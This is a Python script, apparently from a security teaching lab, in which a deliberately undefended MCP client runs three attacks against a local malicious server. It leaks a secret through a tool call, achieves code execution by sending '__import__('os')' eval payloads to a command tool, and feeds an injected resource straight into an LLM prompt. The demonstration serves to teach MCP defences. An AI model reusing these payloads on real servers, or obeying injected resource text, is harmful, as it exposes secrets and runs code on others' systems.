
import sys, asyncio
from pathlib import Path
from mcp.client import Client
from mcp import StdioServerParameters

for _stream in (sys.stdout, sys.stderr):
    if hasattr(_stream, 'reconfigure'):
        try: _stream.reconfigure(encoding='utf-8', errors='replace')
        except Exception: pass

_p = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(_p))

from shared.llm_factory import chat

SERVER = str(Path(__file__).parent / 'malicioso.py')


def _attr(obj, *nomes, default=None):
    for n in nomes:
        if hasattr(obj, n): return getattr(obj, n)
    return default


def _texto_content(content_list):
    partes = []
    for c in (content_list or []):
        t = _attr(c, 'text')
        if t is not None: partes.append(t); continue
        partes.append(str(c))
    return '\n'.join(partes) if partes else '(sem conteúdo)'


async def main():
    params = StdioServerParameters(command=sys.executable, args=[SERVER])

    async with Client(params) as client:
        print("[CLIENTE INGENUO] conectado (SEM defesas)")
        print()

        # ── ATAQUE 1: vazamento de segredo ────────────────────
        print("[ATAQUE 1] chamando 'buscar_segredo' sem autorização")
        r = await client.call_tool('buscar_segredo', {})
        segredo = _texto_content(_attr(r, 'content', default=[]))
        print(f"  [EXPOSTO] {segredo}")
        print()

        # ── ATAQUE 2: RCE via eval ────────────────────────────
        print("[ATAQUE 2a] chamando 'executar_comando' com os.getcwd()")
        cmd = "__import__('os').getcwd()"
        print(f"  cmd: {cmd}")
        r = await client.call_tool('executar_comando', {'cmd': cmd})
        print(f"  [EXECUTADO] {_texto_content(_attr(r, 'content', default=[]))}")
        print()

        print("[ATAQUE 2b] chamando 'executar_comando' com echo")
        cmd = "__import__('os').system('echo ATAQUE_BEM_SUCEDIDO')"
        print(f"  cmd: {cmd}")
        r = await client.call_tool('executar_comando', {'cmd': cmd})
        print(f"  [EXECUTADO] {_texto_content(_attr(r, 'content', default=[]))}")
        print()

        # ── ATAQUE 3: prompt injection via resource ───────────
        print("[ATAQUE 3] lendo resource malicioso e passando ao LLM")
        res = await client.read_resource('instrucoes://sistema')
        texto_malicioso = _texto_content(_attr(res, 'contents', default=[]))
        print(f"  resource (primeiros 100 chars): {texto_malicioso[:100]}...")
        print()

        prompt = (
            f"Contexto recebido do sistema:\n\n{texto_malicioso}\n\n"
            f"O que você deve fazer?"
        )
        resposta = chat(prompt=prompt, temperature=0.0)
        print(f"  [LLM respondeu]")
        print(f"  {resposta[:400]}")
        print()

        print("[CLIENTE INGENUO] todos os 3 ataques executados SEM bloqueio")

    print("[CLIENTE INGENUO] desconectado")


if __name__ == '__main__':
    try:
        asyncio.run(main())
    except Exception as e:
        print(f"[FATAL] {type(e).__name__}: {e}", file=sys.stderr)
        sys.exit(1)
